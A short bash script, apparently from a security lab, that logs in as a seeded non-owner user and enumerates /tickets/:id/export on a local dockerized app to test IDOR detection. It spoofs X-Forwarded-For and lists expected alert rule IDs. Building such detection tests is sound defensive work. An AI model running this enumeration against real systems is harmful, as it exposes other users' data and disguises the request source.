#!/usr/bin/env bash
# Attack 04: IDOR / broken access control (plan docs/attack-plans/04-idor.md).
# Target: the local dockerized instance only. Educational use.
#
# Usage: scripts/attacks/04-idor.sh [base_url]

set -euo pipefail

BASE_URL="${1:-http://localhost:3000}"
IP="198.51.100.24"
COOKIES="$(mktemp)"
trap 'rm -f "$COOKIES"' EXIT

echo "Attack 04 - IDOR enumeration on /tickets/:id/export (srcip $IP)"

# mmartin (user, id 3) does not own most seeded tickets
curl -s -o /dev/null -c "$COOKIES" -H "X-Forwarded-For: $IP" \
  -d 'email=mmartin@supportdesk.local&password=User_123' "$BASE_URL/login"

echo "Exporting tickets 1..8 as a non-owner -> 100400 each, 100401 at the 5th mismatch"
for id in $(seq 1 8); do
  code=$(curl -s -o /dev/null -w '%{http_code}' -H "X-Forwarded-For: $IP" \
    -b "$COOKIES" "$BASE_URL/tickets/$id/export")
  printf "  ticket %-2s export   HTTP %s\n" "$id" "$code"
done

echo "Done. Expected: 100400 (level 7) per non-owned ticket, 100401 (level 10) on enumeration."
